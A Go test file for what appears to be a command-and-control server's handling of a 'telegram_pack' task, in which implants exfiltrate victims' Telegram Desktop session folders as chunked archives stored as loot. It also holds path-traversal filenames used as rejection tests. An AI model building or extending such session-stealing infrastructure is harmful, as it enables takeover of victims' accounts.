package server

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/internal/db"
	"github.com/r0si/zshell/pkg/protocol"
)

// telegramPackTestSetup seeds a tenant-1 agent and a live telegram_pack task.
func telegramPackTestSetup(t *testing.T) (*Server, string, db.Task, string) {
	t.Helper()
	s := mustTenantServer(t)
	oldEncrypt := encryptTaskFieldsFn
	encryptTaskFieldsFn = func(*db.Task) error { return nil }
	t.Cleanup(func() { encryptTaskFieldsFn = oldEncrypt })
	dataDir := t.TempDir()
	s.cfg.Server.DataDir = dataDir
	s.fileChains = newFileChainState()
	const agentID = "tg-pack-agent"
	if err := s.db.Create(&db.Implant{ID: agentID, TenantID: 1, Hostname: "TG", Status: "online"}).Error; err != nil {
		t.Fatal(err)
	}
	task := db.Task{AgentID: agentID, TenantID: 1, Type: protocol.TaskTypeTelegramPack, Command: "", Status: "running"}
	if err := s.db.Create(&task).Error; err != nil {
		t.Fatal(err)
	}
	return s, agentID, task, dataDir
}

// telegramPackArchiveChunks splits payload into upload-typed results chained by
// the per-task file-chain MAC, exactly as the implant's stream helper sends them.
func telegramPackArchiveChunks(t *testing.T, s *Server, agentID string, taskID uint, payload []byte, chunkSize int) []taskResult {
	t.Helper()
	key := s.fileChainKey(agentID)
	if key == nil {
		t.Fatal("file chain key unavailable")
	}
	prev := make([]byte, 32)
	var out []taskResult
	for off := 0; off < len(payload); off += chunkSize {
		end := off + chunkSize
		if end > len(payload) {
			end = len(payload)
		}
		data := payload[off:end]
		mac := linkMAC(t, key, prev, data)
		prev, _ = hex.DecodeString(mac)
		out = append(out, taskResult{
			TaskID:   taskID,
			Type:     "upload",
			Output:   base64.StdEncoding.EncodeToString(data),
			Encoding: "base64",
			Offset:   int64(off),
			Size:     int64(len(data)),
			Filename: "tdata-1700000000.zip",
			MAC:      mac,
		})
	}
	return out
}

func telegramPackManifestJSON(t *testing.T, archiveName string, size int64, exfil bool) string {
	t.Helper()
	body, err := json.Marshal(map[string]any{
		"source":       `C:\Users\Alice\AppData\Roaming\Telegram Desktop\tdata`,
		"archive_path": archiveName,
		"size":         size,
		"entries":      7,
		"exfil":        exfil,
		"elapsed_ms":   42,
	})
	if err != nil {
		t.Fatal(err)
	}
	return string(body)
}

func TestTelegramPackAutoExfilCommitsArchiveToUploads(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	payload := append(bytes.Repeat([]byte{0x50, 0x4b}, 5), []byte("telegram-tdata-bytes")...)
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, payload, 12)

	// The upload chunks keep the task live and stale nothing to disk.
	for _, r := range chunks {
		if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{r}, agentID, time.Now()); err != nil {
			t.Fatalf("process chunk: %v", err)
		}
	}
	var mid db.Task
	if err := s.db.First(&mid, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if mid.Status != "running" {
		t.Fatalf("task status after chunks = %q, want running", mid.Status)
	}
	entries, _ := os.ReadDir(filepath.Join(dataDir, "uploads"))
	if len(entries) != 0 {
		t.Fatalf("staging leaked to uploads before manifest: %v", entries)
	}

	// Exact retry of the last chunk is an idempotent no-op.
	last := chunks[len(chunks)-1]
	last.ResultID = "retry-last"
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{last}, agentID, time.Now()); err != nil {
		t.Fatalf("retry last chunk: %v", err)
	}

	// The terminal manifest commits the assembled archive.
	manifest := taskResult{TaskID: task.ID, Type: protocol.TaskTypeTelegramPack, Output: telegramPackManifestJSON(t, `C:\Users\Alice\AppData\Local\Temp\zshell-telegram-pack\tdata-1700000000.zip`, int64(len(payload)), true)}
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{manifest}, agentID, time.Now()); err != nil {
		t.Fatalf("process manifest: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "completed" {
		t.Fatalf("task status = %q (%s), want completed", got.Status, got.Error)
	}
	stored, err := os.ReadFile(filepath.Join(dataDir, "uploads", agentID, "tdata-1700000000.zip"))
	if err != nil {
		t.Fatalf("stored archive: %v", err)
	}
	if !bytes.Equal(stored, payload) {
		t.Fatalf("stored archive differs from payload")
	}
	var fields map[string]any
	if err := json.Unmarshal([]byte(got.Result), &fields); err != nil {
		t.Fatalf("decode manifest result: %v (%q)", err, got.Result)
	}
	if fields["stored_path"] != "uploads/"+agentID+"/tdata-1700000000.zip" {
		t.Fatalf("stored_path = %v", fields["stored_path"])
	}
	if fields["stored_bytes"].(float64) != float64(len(payload)) {
		t.Fatalf("stored_bytes = %v, want %d", fields["stored_bytes"], len(payload))
	}
	// The staged entry is gone.
	s.stagedArchiveMu.Lock()
	n := len(s.stagedArchives)
	s.stagedArchiveMu.Unlock()
	if n != 0 {
		t.Fatalf("staged archives remaining = %d, want 0", n)
	}
}

func TestTelegramPackKeepManifestWithoutChunksIsAccepted(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	manifest := taskResult{TaskID: task.ID, Type: protocol.TaskTypeTelegramPack, Output: telegramPackManifestJSON(t, `C:\temp\tdata-1.zip`, 999, false)}
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{manifest}, agentID, time.Now()); err != nil {
		t.Fatalf("process keep manifest: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "completed" {
		t.Fatalf("keep manifest status = %q (%s), want completed", got.Status, got.Error)
	}
	if got.Result == "" || !strings.Contains(got.Result, `"exfil":false`) {
		t.Fatalf("keep manifest result = %q", got.Result)
	}
	if entries, _ := os.ReadDir(filepath.Join(dataDir, "uploads")); len(entries) != 0 {
		t.Fatalf("keep mode wrote uploads: %v", entries)
	}
	if _, err := os.Stat(filepath.Join(dataDir, "uploads", agentID, "tdata-1.zip")); !os.IsNotExist(err) {
		t.Fatalf("keep mode stored an archive: %v", err)
	}
}

func TestTelegramPackManifestExfilWithoutChunksFails(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	manifest := taskResult{TaskID: task.ID, Type: protocol.TaskTypeTelegramPack, Output: telegramPackManifestJSON(t, `C:\t\tdata-1.zip`, 10, true)}
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{manifest}, agentID, time.Now()); err != nil {
		t.Fatalf("process manifest: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "failed" || !strings.Contains(got.Error, "no archive chunks") {
		t.Fatalf("status=%q error=%q, want failed with no archive chunks", got.Status, got.Error)
	}
	if got.Result != "" {
		t.Fatalf("failed task kept a result: %q", got.Result)
	}
	if entries, _ := os.ReadDir(filepath.Join(dataDir, "uploads")); len(entries) != 0 {
		t.Fatalf("failed manifest wrote uploads: %v", entries)
	}
}

func TestTelegramPackBadChunkFailsClosedAndDropsStagedBytes(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	payload := []byte("0123456789abcdefghijklmnopqrstuvwxyz")
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, payload, 10)

	// The first two chunks stage cleanly.
	for _, r := range chunks[:2] {
		if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{r}, agentID, time.Now()); err != nil {
			t.Fatalf("process good chunk: %v", err)
		}
	}

	// A gap (skipping chunk 2's offset) is rejected and finalises the task failed.
	gap := chunks[2]
	gap.Offset += 1
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{gap}, agentID, time.Now()); err != nil {
		t.Fatalf("process gap chunk: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "failed" || !strings.Contains(got.Error, "offset") {
		t.Fatalf("gap status=%q error=%q, want failed offset error", got.Status, got.Error)
	}
	if got.Result != "" {
		t.Fatalf("failed task kept a result: %q", got.Result)
	}
	s.stagedArchiveMu.Lock()
	n := len(s.stagedArchives)
	s.stagedArchiveMu.Unlock()
	if n != 0 {
		t.Fatalf("staged archives after gap = %d, want 0", n)
	}
	if entries, _ := os.ReadDir(filepath.Join(dataDir, "uploads")); len(entries) != 0 {
		t.Fatalf("failed transfer wrote uploads: %v", entries)
	}
}

func TestTelegramPackTamperedChunkMACFailsClosed(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	payload := []byte("first-chunk-payload-second-chunk")
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, payload, 12)
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{chunks[0]}, agentID, time.Now()); err != nil {
		t.Fatalf("process chunk 0: %v", err)
	}
	// Tamper with the second chunk's payload: its MAC no longer matches.
	bad := chunks[1]
	bad.Output = base64.StdEncoding.EncodeToString([]byte("XXXXXXXXXXXX"))
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{bad}, agentID, time.Now()); err != nil {
		t.Fatalf("process tampered chunk: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "failed" || !strings.Contains(got.Error, "integrity") {
		t.Fatalf("tampered status=%q error=%q, want failed integrity", got.Status, got.Error)
	}
	if entries, _ := os.ReadDir(filepath.Join(dataDir, "uploads")); len(entries) != 0 {
		t.Fatalf("tampered transfer wrote uploads: %v", entries)
	}
}

func TestTelegramPackManifestMismatchFailsAndDropsArchive(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	payload := []byte("archive-bytes-for-mismatch-test")
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, payload, 8)
	for _, r := range chunks {
		if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{r}, agentID, time.Now()); err != nil {
			t.Fatalf("process chunk: %v", err)
		}
	}
	// Manifest declares a different size than what was staged.
	manifest := taskResult{TaskID: task.ID, Type: protocol.TaskTypeTelegramPack, Output: telegramPackManifestJSON(t, `C:\t\tdata-1700000000.zip`, int64(len(payload)+1), true)}
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{manifest}, agentID, time.Now()); err != nil {
		t.Fatalf("process mismatched manifest: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "failed" || !strings.Contains(got.Error, "manifest declares") {
		t.Fatalf("status=%q error=%q, want failed manifest mismatch", got.Status, got.Error)
	}
	if _, err := os.Stat(filepath.Join(dataDir, "uploads", agentID, "tdata-1700000000.zip")); !os.IsNotExist(err) {
		t.Fatalf("mismatch still stored an archive: %v", err)
	}
	s.stagedArchiveMu.Lock()
	n := len(s.stagedArchives)
	s.stagedArchiveMu.Unlock()
	if n != 0 {
		t.Fatalf("staged archives after mismatch = %d, want 0", n)
	}
}

func TestTelegramPackChunksWithoutExfilManifestFailsAndDrops(t *testing.T) {
	s, agentID, task, dataDir := telegramPackTestSetup(t)
	payload := []byte("archive-bytes-no-exfil-flag")
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, payload, 8)
	for _, r := range chunks {
		if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{r}, agentID, time.Now()); err != nil {
			t.Fatalf("process chunk: %v", err)
		}
	}
	manifest := taskResult{TaskID: task.ID, Type: protocol.TaskTypeTelegramPack, Output: telegramPackManifestJSON(t, `C:\t\tdata-1700000000.zip`, int64(len(payload)), false)}
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{manifest}, agentID, time.Now()); err != nil {
		t.Fatalf("process manifest: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "failed" || !strings.Contains(got.Error, "did not mark exfil") {
		t.Fatalf("status=%q error=%q, want failed exfil flag", got.Status, got.Error)
	}
	if entries, _ := os.ReadDir(filepath.Join(dataDir, "uploads")); len(entries) != 0 {
		t.Fatalf("mismatched manifest wrote uploads: %v", entries)
	}
}

func TestTelegramPackChunkMissingMACFails(t *testing.T) {
	s, agentID, task, _ := telegramPackTestSetup(t)
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, []byte("payload-without-mac"), 8)
	bad := chunks[0]
	bad.MAC = ""
	if err := s.processTaskResults(db.Implant{ID: agentID}, []taskResult{bad}, agentID, time.Now()); err != nil {
		t.Fatalf("process chunk: %v", err)
	}
	var got db.Task
	if err := s.db.First(&got, task.ID).Error; err != nil {
		t.Fatal(err)
	}
	if got.Status != "failed" || !strings.Contains(got.Error, "MAC") {
		t.Fatalf("status=%q error=%q, want failed missing MAC", got.Status, got.Error)
	}
}

func TestStagedArchiveTTLAndUnsafeNames(t *testing.T) {
	s, agentID, task, _ := telegramPackTestSetup(t)
	s.stagedArchiveMu.Lock()
	s.stagedArchives = map[uint]*stagedArchive{
		999999: {agentID: "other", filename: "old.zip", updated: time.Now().Add(-telegramPackStageTTL - time.Minute)},
	}
	s.stagedArchiveMu.Unlock()
	chunks := telegramPackArchiveChunks(t, s, agentID, task.ID, []byte("0123456789abcdefghij"), 8)
	if err := s.stageTelegramPackChunk(agentID, &task, chunks[0], time.Now()); err != nil {
		t.Fatalf("stage after TTL: %v", err)
	}
	s.stagedArchiveMu.Lock()
	_, stale := s.stagedArchives[999999]
	s.stagedArchiveMu.Unlock()
	if stale {
		t.Fatal("stale staged archive was not evicted lazily")
	}
	for _, name := range []string{"", "..", "../evil.zip", `..\evil.zip`, "a/b.zip", ".hidden", "x.tmp", "bad\x00.zip", strings.Repeat("a", 200) + ".zip"} {
		bad := chunks[0]
		bad.Filename = name
		if err := s.stageTelegramPackChunk(agentID, &task, bad, time.Now()); err == nil {
			t.Errorf("unsafe filename %q staged", name)
		}
	}
}

func TestAgentUploadsRoutesListServeAndTenantScope(t *testing.T) {
	s, agentID, _, dataDir := telegramPackTestSetup(t)
	dir := filepath.Join(dataDir, "uploads", agentID)
	if err := os.MkdirAll(dir, 0700); err != nil {
		t.Fatal(err)
	}
	content := []byte("PK\x03\x04-stored-upload")
	if err := os.WriteFile(filepath.Join(dir, "tdata-123.zip"), content, 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".staging.tmp"), []byte("partial"), 0600); err != nil {
		t.Fatal(err)
	}

	c, w := tenantScopedAdminContext(s, t, "viewer", 1)
	c.Params = gin.Params{{Key: "id", Value: agentID}}
	s.handleListAgentUploads(c)
	if w.Code != http.StatusOK {
		t.Fatalf("list uploads status=%d body=%s", w.Code, w.Body.String())
	}
	var env struct {
		Data struct {
			Uploads []uploadFileDTO `json:"uploads"`
			Total   int             `json:"total"`
		} `json:"data"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &env); err != nil {
		t.Fatalf("decode list: %v (%s)", err, w.Body.String())
	}
	if env.Data.Total != 1 || len(env.Data.Uploads) != 1 || env.Data.Uploads[0].Filename != "tdata-123.zip" || env.Data.Uploads[0].Size != int64(len(content)) {
		t.Fatalf("uploads = %+v total=%d", env.Data.Uploads, env.Data.Total)
	}

	// Serve the stored archive.
	c, w = tenantScopedAdminContext(s, t, "viewer", 1)
	c.Params = gin.Params{{Key: "id", Value: agentID}, {Key: "filename", Value: "tdata-123.zip"}}
	s.handleServeUpload(c)
	if w.Code != http.StatusOK || !bytes.Equal(w.Body.Bytes(), content) {
		t.Fatalf("serve upload status=%d body=%q", w.Code, w.Body.String())
	}

	// Unsafe names are refused without touching other files.
	for _, name := range []string{"..", "../x.zip", "..\\x.zip", ".staging.tmp", "sub/x.zip"} {
		c, w = tenantScopedAdminContext(s, t, "viewer", 1)
		c.Params = gin.Params{{Key: "id", Value: agentID}, {Key: "filename", Value: name}}
		s.handleServeUpload(c)
		if w.Code == http.StatusOK {
			t.Errorf("unsafe filename %q was served", name)
		}
	}

	// Another tenant cannot list or serve the agent's uploads.
	c, w = tenantScopedAdminContext(s, t, "foreign", 2)
	c.Params = gin.Params{{Key: "id", Value: agentID}}
	s.handleListAgentUploads(c)
	if w.Code != http.StatusNotFound {
		t.Fatalf("foreign list status=%d, want 404", w.Code)
	}
	c, w = tenantScopedAdminContext(s, t, "foreign", 2)
	c.Params = gin.Params{{Key: "id", Value: agentID}, {Key: "filename", Value: "tdata-123.zip"}}
	s.handleServeUpload(c)
	if w.Code == http.StatusOK {
		t.Fatalf("foreign serve status=200 body=%s", w.Body.String())
	}
}

func TestLootBulkDeleteRemovesStoredUpload(t *testing.T) {
	s, agentID, _, dataDir := telegramPackTestSetup(t)
	dir := filepath.Join(dataDir, "uploads", agentID)
	if err := os.MkdirAll(dir, 0700); err != nil {
		t.Fatal(err)
	}
	target := filepath.Join(dir, "tdata-9.zip")
	if err := os.WriteFile(target, []byte("zip"), 0600); err != nil {
		t.Fatal(err)
	}
	body, _ := json.Marshal(map[string]any{"ids": []string{"upload:" + agentID + ":tdata-9.zip"}})
	c, w := tenantScopedAdminContext(s, t, "owner", 1)
	c.Request, _ = http.NewRequest(http.MethodPost, "/loot/bulk-delete", bytes.NewReader(body))
	c.Request.Header.Set("Content-Type", "application/json")
	s.handleLootBulkDelete(c)
	if w.Code != http.StatusOK {
		t.Fatalf("delete status=%d body=%s", w.Code, w.Body.String())
	}
	if _, err := os.Stat(target); !os.IsNotExist(err) {
		t.Fatalf("uploaded file still exists after delete: %v", err)
	}
}
